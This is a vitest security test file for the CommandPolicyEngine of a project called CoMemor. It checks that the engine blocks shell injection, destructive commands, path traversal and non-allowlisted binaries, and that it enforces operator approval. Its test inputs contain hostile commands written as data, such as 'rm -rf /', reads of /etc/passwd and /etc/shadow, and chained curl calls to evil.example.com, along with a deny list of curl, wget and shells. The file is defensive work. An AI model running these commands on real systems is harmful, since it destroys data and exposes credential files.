// SPDX-FileCopyrightText: 2026 Prasanna Sai S and CoMemor contributors
//
// SPDX-License-Identifier: GPL-3.0-only

/**
 * Security tests for CommandPolicyEngine (Phase 4).
 * Covers: path traversal, shell metacharacters, destructive commands,
 * secret redaction, stale lockfiles, approval gate enforcement.
 */

import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  CommandPolicyEngine,
  ALLOWED_BINARIES,
  tokenizeCommand,
  isOutsideWorkspace,
  isPathLikeArgument,
} from '../../src/policy/commandPolicy.js';

function makeTmpDir(): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), 'cpe-test-'));
}

describe('CommandPolicyEngine — shell metacharacter injection', () => {
  let engine: CommandPolicyEngine;
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTmpDir();
    engine = new CommandPolicyEngine(tmpDir);
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  const metacharCases = [
    { input: 'npm test; rm -rf /', label: 'semicolon chaining' },
    { input: 'npm test && curl http://evil.example.com', label: 'double-ampersand chaining' },
    { input: 'npm test | cat /etc/passwd', label: 'pipe redirection' },
    { input: 'npm test > /tmp/out.txt', label: 'stdout redirection' },
    { input: 'npm test < /dev/urandom', label: 'stdin redirection' },
    { input: 'npm test $(curl evil.example.com)', label: 'command substitution $()' },
    { input: 'npm test `whoami`', label: 'command substitution backtick' },
    { input: 'npm test\nrm -rf /', label: 'newline injection' },
    { input: 'npm test\rrm -rf /', label: 'carriage return injection' },
  ];

  for (const { input, label } of metacharCases) {
    it(`blocks: ${label}`, () => {
      const result = engine.validateCommand(input);
      expect(result.allowed).toBe(false);
      expect(result.risk).toBe('high');
    });
  }
});

describe('CommandPolicyEngine — destructive commands', () => {
  let engine: CommandPolicyEngine;
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTmpDir();
    engine = new CommandPolicyEngine(tmpDir);
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  const destructiveCases = [
    'rm -rf /',
    'sudo npm install',
    'su root',
    'chmod 777 /etc/passwd',
    'chown root /etc/shadow',
    'git reset --hard HEAD~50',
    'git clean -fdx',
    'npm publish',
  ];

  for (const cmd of destructiveCases) {
    it(`blocks: ${cmd}`, () => {
      const result = engine.validateCommand(cmd);
      expect(result.allowed).toBe(false);
      expect(result.risk).toBe('high');
    });
  }
});

describe('CommandPolicyEngine — path traversal', () => {
  let engine: CommandPolicyEngine;
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTmpDir();
    engine = new CommandPolicyEngine(tmpDir);
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it('blocks path traversal outside workspace via ../', () => {
    const result = engine.validateCommand('npm test ../../etc/passwd');
    // The binary npm IS allowed but the arg escapes workspace
    expect(result.allowed).toBe(false);
    expect(result.risk).toBe('high');
  });

  it('allows paths that resolve inside workspace', () => {
    const result = engine.validateCommand('npm test ./src/index.ts');
    expect(result.allowed).toBe(true);
  });

  it('blocks quoted path traversal and quoted absolute paths outside workspace', () => {
    const escapingCommands = [
      'python "../outside/exploit.py"',
      "python '../outside/exploit.py'",
      'pytest "/etc/passwd"',
      'pytest "C:\\\\Windows\\\\System32\\\\evil.py"',
      'tsc --project="../outside/tsconfig.json"',
      "tsc --project='../outside/tsconfig.json'",
    ];

    for (const cmd of escapingCommands) {
      const result = engine.validateCommand(cmd);
      expect(result.allowed, `Expected "${cmd}" to be blocked`).toBe(false);
      expect(result.risk).toBe('high');
      expect(result.reason).toContain('Workspace escape attempt');
    }
  });

  it('allows quoted paths that resolve inside workspace', () => {
    expect(engine.validateCommand('npm test "./src/index.ts"').allowed).toBe(true);
    expect(engine.validateCommand("tsc --project='./tsconfig.json'").allowed).toBe(true);
  });

  it('blocks quoted non-allowlisted binary paths', () => {
    const result = engine.validateCommand('"/usr/bin/bash" --version');
    expect(result.allowed).toBe(false);
    expect(result.risk).toBe('high');
  });

  it('preserves quoted arguments containing spaces and handles escaped quotes', () => {
    const spaced = tokenizeCommand('python "src/my script.py" --flag "a\\"b"');
    expect(spaced).toEqual({
      ok: true,
      tokens: ['python', 'src/my script.py', '--flag', 'a"b'],
    });

    const allowed = engine.validateCommand('python "src/my script.py"');
    expect(allowed.allowed).toBe(true);
    expect(allowed.parsed?.args).toEqual(['src/my script.py']);

    const escaped = engine.validateCommand('python "../other dir/exploit.py"');
    expect(escaped.allowed).toBe(false);
    expect(escaped.risk).toBe('high');
  });

  it('rejects malformed or unterminated quotes', () => {
    for (const cmd of ['python "../outside.py', "pytest '/etc/passwd", 'npm test "src/a b.ts']) {
      const result = engine.validateCommand(cmd);
      expect(result.allowed, `Expected "${cmd}" to be rejected`).toBe(false);
      expect(result.risk).toBe('high');
      expect(result.reason).toContain('unterminated');
    }
  });

  it('enforces cross-platform path containment rules', () => {
    // Different Windows drive letters
    expect(isOutsideWorkspace('C:\\workspace', 'D:\\workspace\\index.ts')).toBe(true);

    // UNC paths
    expect(isOutsideWorkspace('C:\\workspace', '\\\\server\\share\\file.py')).toBe(true);
    expect(isOutsideWorkspace('/tmp/workspace', '//server/share/file.py')).toBe(true);

    // Windows paths evaluated against a POSIX workspace
    expect(isOutsideWorkspace('/tmp/workspace', 'C:\\Windows\\System32\\evil.py')).toBe(true);

    // Mixed forward and backward separators
    expect(isOutsideWorkspace('/tmp/workspace', 'src\\../../etc/passwd')).toBe(true);
    expect(isOutsideWorkspace('C:\\workspace', 'src/..\\..\\outside.py')).toBe(true);
    expect(isOutsideWorkspace('C:\\workspace', 'src/sub\\file.ts')).toBe(false);

    // Windows case-insensitive comparisons (including prefix trick)
    expect(isOutsideWorkspace('C:\\Workspace', 'c:\\workspace\\src\\index.ts')).toBe(false);
    expect(isOutsideWorkspace('C:\\Workspace', 'c:\\workspace-evil\\index.ts')).toBe(true);

    // Policy engine rejects UNC paths directly
    const unc = engine.validateCommand('pytest "\\\\server\\share\\test.py"');
    expect(unc.allowed).toBe(false);
    expect(unc.risk).toBe('high');
  });
});

describe('tokenizeCommand — regression tests', () => {
  it('preserves quoted paths containing spaces', () => {
    expect(tokenizeCommand('python "src/my dir/my script.py"')).toEqual({
      ok: true,
      tokens: ['python', 'src/my dir/my script.py'],
    });
    expect(tokenizeCommand("pytest 'tests/unit tests/app test.py'")).toEqual({
      ok: true,
      tokens: ['pytest', 'tests/unit tests/app test.py'],
    });
    expect(tokenizeCommand('tsc --project="config dir/tsconfig.json"')).toEqual({
      ok: true,
      tokens: ['tsc', '--project=config dir/tsconfig.json'],
    });
  });

  it('handles escaped quotes and escaped backslashes inside double quotes', () => {
    expect(tokenizeCommand('python "src/quote\\"name.py"')).toEqual({
      ok: true,
      tokens: ['python', 'src/quote"name.py'],
    });
    expect(tokenizeCommand('python "src/dir\\\\file.py"')).toEqual({
      ok: true,
      tokens: ['python', 'src/dir\\file.py'],
    });
    expect(tokenizeCommand('python src/it\\\'s.py src/a\\"b.py')).toEqual({
      ok: true,
      tokens: ['python', "src/it's.py", 'src/a"b.py'],
    });
  });

  it('preserves empty quoted arguments', () => {
    expect(tokenizeCommand('python "" --flag \'\' src/app.py')).toEqual({
      ok: true,
      tokens: ['python', '', '--flag', '', 'src/app.py'],
    });
    expect(tokenizeCommand('npm ""')).toEqual({
      ok: true,
      tokens: ['npm', ''],
    });
  });

  it('rejects unterminated quotes including trailing escaped quotes', () => {
    const cases = [
      { input: 'python "src/unterminated.py', kind: 'double' },
      { input: "pytest 'tests/unterminated.py", kind: 'single' },
      { input: 'python "trailing escape\\"', kind: 'double' },
    ];
    for (const { input, kind } of cases) {
      const result = tokenizeCommand(input);
      expect(result.ok, `Expected "${input}" to fail tokenization`).toBe(false);
      if (!result.ok) {
        expect(result.error).toContain(`unterminated ${kind} quote`);
      }
    }
  });
});

describe('isOutsideWorkspace — cross-platform regression tests', () => {
  it('blocks different Windows drives against Windows-style workspace roots', () => {
    expect(isOutsideWorkspace('C:\\workspace', 'D:\\workspace\\index.ts')).toBe(true);
    expect(isOutsideWorkspace('c:\\workspace', 'd:/workspace/index.ts')).toBe(true);
    expect(isOutsideWorkspace('C:\\workspace', 'D:secret.txt')).toBe(true);
    expect(isOutsideWorkspace('C:\\workspace', 'c:\\workspace\\src\\index.ts')).toBe(false);
  });

  it('blocks UNC paths against both Windows and POSIX workspace roots', () => {
    expect(isOutsideWorkspace('C:\\workspace', '\\\\server\\share\\file.py')).toBe(true);
    expect(isOutsideWorkspace('C:\\workspace', '//server/share/file.py')).toBe(true);
    expect(isOutsideWorkspace('/srv/workspace', '\\\\server\\share\\file.py')).toBe(true);
    expect(isOutsideWorkspace('/srv/workspace', '//server/share/file.py')).toBe(true);
  });

  it('blocks Windows drive paths when evaluated against POSIX workspace roots', () => {
    expect(isOutsideWorkspace('/srv/workspace', 'C:\\Windows\\System32\\evil.py')).toBe(true);
    expect(isOutsideWorkspace('/srv/workspace', 'c:/etc/passwd')).toBe(true);
    expect(isOutsideWorkspace('/srv/workspace', 'D:')).toBe(true);
  });

  it('normalizes mixed forward and backward separators', () => {
    expect(isOutsideWorkspace('C:\\workspace', 'src/sub\\file.ts')).toBe(false);
    expect(isOutsideWorkspace('C:\\workspace', 'src/..\\..\\outside.py')).toBe(true);
    expect(isOutsideWorkspace('C:/workspace', 'src\\nested/file.ts')).toBe(false);
    expect(isOutsideWorkspace('/srv/workspace', 'src\\sub/file.ts')).toBe(false);
    expect(isOutsideWorkspace('/srv/workspace', 'src\\../../etc/passwd')).toBe(true);
  });

  it('performs case-insensitive containment checks for Windows-style roots', () => {
    expect(isOutsideWorkspace('C:\\Workspace', 'c:\\workspace\\src\\index.ts')).toBe(false);
    expect(isOutsideWorkspace('C:\\Workspace', 'C:\\WORKSPACE\\SRC\\INDEX.TS')).toBe(false);
    expect(isOutsideWorkspace('C:\\Workspace', 'c:\\workspace')).toBe(false);
    expect(isOutsideWorkspace('C:\\Workspace', 'c:\\workspace-evil\\index.ts')).toBe(true);
    expect(isOutsideWorkspace('C:\\Workspace', 'C:\\workspace\\..\\workspace2\\file.ts')).toBe(
      true,
    );
  });
});

describe('CommandPolicyEngine — binary allowlist', () => {
  let engine: CommandPolicyEngine;
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTmpDir();
    engine = new CommandPolicyEngine(tmpDir);
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it('allows all explicitly allowlisted binaries', () => {
    for (const binary of ALLOWED_BINARIES) {
      const result = engine.validateCommand(`${binary} --version`);
      expect(result.allowed).toBe(true);
    }
  });

  const forbiddenBinaries = [
    'curl',
    'wget',
    'bash',
    'sh',
    'powershell',
    'cmd',
    'python2',
    'node',
    'cat',
  ];
  for (const binary of forbiddenBinaries) {
    it(`blocks non-allowlisted binary: ${binary}`, () => {
      const result = engine.validateCommand(`${binary} --version`);
      expect(result.allowed).toBe(false);
    });
  }

  it('blocks empty command string', () => {
    const result = engine.validateCommand('');
    expect(result.allowed).toBe(false);
    expect(result.risk).toBe('high');
  });
});

describe('CommandPolicyEngine — approval gate', () => {
  let engine: CommandPolicyEngine;
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTmpDir();
    engine = new CommandPolicyEngine(tmpDir);
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it('returns pending_approval when no approvals-resolved.jsonl exists', async () => {
    const result = await engine.verifyFix('npm test', false);
    expect(result.status).toBe('pending_approval');
    expect(result.approvalId).toBeDefined();
  });

  it('queues approval in approvals-pending.jsonl with structured risk and reasons when live run blocked', async () => {
    const result = await engine.verifyFix('npx eslint .', false);
    expect(result.status).toBe('pending_approval');

    const pendingPath = path.join(tmpDir, '.agent-memory', 'approvals-pending.jsonl');
    expect(fs.existsSync(pendingPath)).toBe(true);
    const content = fs.readFileSync(pendingPath, 'utf8').trim();
    const parsed = JSON.parse(content) as {
      approvalId: string;
      requestedCommand: string;
      risk: { level: string; reasons: string[] };
    };
    expect(parsed.approvalId).toBe(result.approvalId);
    expect(parsed.requestedCommand).toBe('npx eslint .');
    expect(parsed.risk).toEqual({
      level: 'high',
      reasons: expect.arrayContaining([expect.stringContaining('npx')]),
    });
  });

  it('dry-run is allowed for any policy-passing command', async () => {
    const result = await engine.verifyFix('npm test', true);
    expect(result.status).toBe('dry_run_allowed');
  });

  it('resolves execution when matching approval exists in approvals-resolved.jsonl', () => {
    // Write a resolved approval
    const memoryDir = path.join(tmpDir, '.agent-memory');
    fs.mkdirSync(memoryDir, { recursive: true });
    const approval = {
      approvalId: 'appr_test001',
      createdAt: new Date().toISOString(),
      command: 'npm test',
      decision: 'approve',
      resolvedBy: 'operator',
      resolvedAt: new Date().toISOString(),
    };
    fs.writeFileSync(
      path.join(memoryDir, 'approvals-resolved.jsonl'),
      JSON.stringify(approval) + '\n',
      'utf8',
    );

    const isApproved = engine.hasResolvedApproval('npm test');
    expect(isApproved).toBe(true);
  });

  it('does not approve when approval entry has decision=reject', () => {
    const memoryDir = path.join(tmpDir, '.agent-memory');
    fs.mkdirSync(memoryDir, { recursive: true });
    const approval = {
      approvalId: 'appr_rejected',
      createdAt: new Date().toISOString(),
      command: 'npm test',
      decision: 'reject',
      resolvedBy: 'operator',
    };
    fs.writeFileSync(
      path.join(memoryDir, 'approvals-resolved.jsonl'),
      JSON.stringify(approval) + '\n',
      'utf8',
    );

    expect(engine.hasResolvedApproval('npm test')).toBe(false);
  });

  it('does not approve when approval entry has decision=deny (dashboard bridge format)', () => {
    const memoryDir = path.join(tmpDir, '.agent-memory');
    fs.mkdirSync(memoryDir, { recursive: true });
    const approval = {
      approvalId: 'appr_denied',
      createdAt: new Date().toISOString(),
      command: 'npm test',
      decision: 'deny',
      operatorNotes: 'Denied in dashboard',
      resolvedAt: new Date().toISOString(),
    };
    fs.writeFileSync(
      path.join(memoryDir, 'approvals-resolved.jsonl'),
      JSON.stringify(approval) + '\n',
      'utf8',
    );

    expect(engine.hasResolvedApproval('npm test', 'appr_denied')).toBe(false);
    expect(engine.hasResolvedApproval('npm test')).toBe(false);
  });

  it('recognizes approve records written in Dashboard Bridge format', () => {
    const memoryDir = path.join(tmpDir, '.agent-memory');
    fs.mkdirSync(memoryDir, { recursive: true });
    const approval = {
      approvalId: 'appr_bridge_approved',
      command: 'npm test',
      decision: 'approve',
      operatorNotes: 'Approved via Dashboard UI',
      resolvedAt: new Date().toISOString(),
    };
    fs.writeFileSync(
      path.join(memoryDir, 'approvals-resolved.jsonl'),
      JSON.stringify(approval) + '\n',
      'utf8',
    );

    expect(engine.hasResolvedApproval('npm test', 'appr_bridge_approved')).toBe(true);
    expect(engine.hasResolvedApproval('npm test')).toBe(true);
  });
});

describe('CommandPolicyEngine — secret redaction in outputs', () => {
  let engine: CommandPolicyEngine;
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = makeTmpDir();
    engine = new CommandPolicyEngine(tmpDir);
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it('dry-run correctly blocks secret-containing commands', () => {
    // A command containing secret references should be policy-checked, not executed
    // The redaction concern here is on outputs from execution — we test policy blocks
    const secretCmd = 'curl https://api.example.com -H "Authorization: Bearer sk-secret-token"';
    const result = engine.validateCommand(secretCmd);
    // curl is not allowlisted
    expect(result.allowed).toBe(false);
  });

  it('dry_run_denied for policy violations', async () => {
    const result = await engine.verifyFix('rm -rf /tmp', true);
    expect(result.status).toBe('dry_run_denied');
  });
});

describe('CommandPolicyEngine — stale lockfile detection', () => {
  it('getLockfileHashes returns sha256 hex digests for present lockfiles', async () => {
    const tmpDir = makeTmpDir();
    try {
      // Write a fake package-lock.json
      fs.writeFileSync(path.join(tmpDir, 'package-lock.json'), '{"lockfileVersion":3}', 'utf8');
      const { getLockfileHashes } = await import('../../src/core/staleness.js');
      const hashes = getLockfileHashes(tmpDir);
      // Canonical format matches what recordFailure persists in
      // MemoryRecord.environment.lockfileHashes (raw SHA-256 hex, per types.ts).
      expect(hashes['package-lock.json']).toMatch(/^[a-f0-9]{64}$/);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('checkRecordStaleness flags stale record when lockfile changed', async () => {
    const tmpDir = makeTmpDir();
    try {
      const { checkRecordStaleness, getLockfileHashes } =
        await import('../../src/core/staleness.js');

      // Create an initial lockfile
      fs.writeFileSync(path.join(tmpDir, 'package-lock.json'), '{"lockfileVersion":3}', 'utf8');
      const originalHashes = getLockfileHashes(tmpDir);

      // Now change the lockfile (simulate drift)
      fs.writeFileSync(
        path.join(tmpDir, 'package-lock.json'),
        '{"lockfileVersion":3,"updated":true}',
        'utf8',
      );

      const mockRecord = {
        schemaVersion: 1 as const,
        id: 'rec_stale001',
        createdAt: new Date().toISOString(),
        repositoryId: 'test-repo',
        command: 'npm test',
        exitCode: 1,
        rawOutputRedacted: 'error',
        normalizedOutput: 'error',
        fingerprint: 'sha256:abc',
        normalizerVersion: 1,
        fix: { commands: ['npm test'], explanation: 'fix', risk: 'low' as const },
        environment: {
          os: 'linux',
          node: 'v20.0.0',
          packageManager: 'npm',
          lockfileHashes: originalHashes,
        },
        verification: {
          status: 'unknown' as const,
          verifiedAt: null,
          method: 'dry_run',
          wilsonLowerBound: null,
        },
        provenance: { author: 'developer', commit: null },
        supersedes: null,
        tags: [],
        poisoningFlag: null,
      };

      const result = checkRecordStaleness(mockRecord, tmpDir, 1);
      expect(result.isStale).toBe(true);
      expect(result.staleReasons.some((r) => r.includes('package-lock.json'))).toBe(true);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('checkRecordStaleness flags stale record when normalizer version is behind', async () => {
    const { checkRecordStaleness } = await import('../../src/core/staleness.js');
    const tmpDir = makeTmpDir();
    try {
      const mockRecord = {
        schemaVersion: 1 as const,
        id: 'rec_normstale',
        createdAt: new Date().toISOString(),
        repositoryId: 'test-repo',
        command: 'npm test',
        exitCode: 1,
        rawOutputRedacted: 'error',
        normalizedOutput: 'error',
        fingerprint: 'sha256:abc',
        normalizerVersion: 1, // old version
        fix: { commands: ['npm test'], explanation: 'fix', risk: 'low' as const },
        environment: { os: 'linux', node: 'v20.0.0', packageManager: 'npm', lockfileHashes: {} },
        verification: {
          status: 'unknown' as const,
          verifiedAt: null,
          method: 'dry_run',
          wilsonLowerBound: null,
        },
        provenance: { author: 'developer', commit: null },
        supersedes: null,
        tags: [],
        poisoningFlag: null,
      };

      const result = checkRecordStaleness(mockRecord, tmpDir, 2); // current version = 2
      expect(result.isStale).toBe(true);
      expect(result.staleReasons.some((r) => r.includes('Normalizer version'))).toBe(true);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('checkRecordStaleness flags TTL expiry for old records', async () => {
    const { checkRecordStaleness } = await import('../../src/core/staleness.js');
    const tmpDir = makeTmpDir();
    try {
      const old = new Date();
      old.setDate(old.getDate() - 91); // 91 days ago, past 90-day TTL

      const mockRecord = {
        schemaVersion: 1 as const,
        id: 'rec_old001',
        createdAt: old.toISOString(),
        repositoryId: 'test-repo',
        command: 'npm test',
        exitCode: 1,
        rawOutputRedacted: 'error',
        normalizedOutput: 'error',
        fingerprint: 'sha256:abc',
        normalizerVersion: 1,
        fix: { commands: ['npm test'], explanation: 'fix', risk: 'low' as const },
        environment: { os: 'linux', node: 'v20.0.0', packageManager: 'npm', lockfileHashes: {} },
        verification: {
          status: 'unknown' as const,
          verifiedAt: null,
          method: 'dry_run',
          wilsonLowerBound: null,
        },
        provenance: { author: 'developer', commit: null },
        supersedes: null,
        tags: [],
        poisoningFlag: null,
      };

      const result = checkRecordStaleness(mockRecord, tmpDir, 1);
      expect(result.isStale).toBe(true);
      expect(result.staleReasons.some((r) => r.includes('90-day TTL'))).toBe(true);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});

describe('Wilson-score lower bound', () => {
  it('returns null for zero trials', async () => {
    const { calculateWilsonScoreLowerBound } = await import('../../src/core/staleness.js');
    expect(calculateWilsonScoreLowerBound(0, 0)).toBeNull();
  });

  it('returns a value in [0,1] for valid inputs', async () => {
    const { calculateWilsonScoreLowerBound } = await import('../../src/core/staleness.js');
    const lb = calculateWilsonScoreLowerBound(8, 10);
    expect(lb).not.toBeNull();
    if (lb === null) throw new Error('Expected non-null lb');
    expect(lb).toBeGreaterThanOrEqual(0);
    expect(lb).toBeLessThanOrEqual(1);
  });

  it('all successes gives a higher lower bound than half successes', async () => {
    const { calculateWilsonScoreLowerBound } = await import('../../src/core/staleness.js');
    const allPass = calculateWilsonScoreLowerBound(10, 10);
    const halfPass = calculateWilsonScoreLowerBound(5, 10);
    if (allPass === null || halfPass === null) throw new Error('Expected non-null Wilson bounds');
    expect(allPass).toBeGreaterThan(halfPass);
  });
});

describe('isPathLikeArgument: drive-relative Windows paths', () => {
  it('treats drive-relative paths as path-like for a Windows workspace root', () => {
    expect(isPathLikeArgument('C:\\workspace', 'D:secret.txt')).toBe(true);
    expect(isPathLikeArgument('C:\\workspace', 'c:secret.txt')).toBe(true);
    // ...and they are then blocked by the containment check
    expect(isOutsideWorkspace('C:\\workspace', 'D:secret.txt')).toBe(true);
  });

  it('does not treat drive-relative-looking names as path-like for a POSIX workspace root', () => {
    expect(isPathLikeArgument('/srv/workspace', 'D:foo')).toBe(false);
    expect(isPathLikeArgument('/srv/workspace', 'D:secret.txt')).toBe(false);
  });

  it('still treats full drive paths as path-like regardless of workspace root', () => {
    expect(isPathLikeArgument('/srv/workspace', 'D:\\secret.txt')).toBe(true);
    expect(isPathLikeArgument('C:\\workspace', 'D:\\secret.txt')).toBe(true);
  });

  it('does not flag ordinary arguments', () => {
    expect(isPathLikeArgument('C:\\workspace', 'build')).toBe(false);
    expect(isPathLikeArgument('C:\\workspace', 'pkg:name')).toBe(false);
  });
});
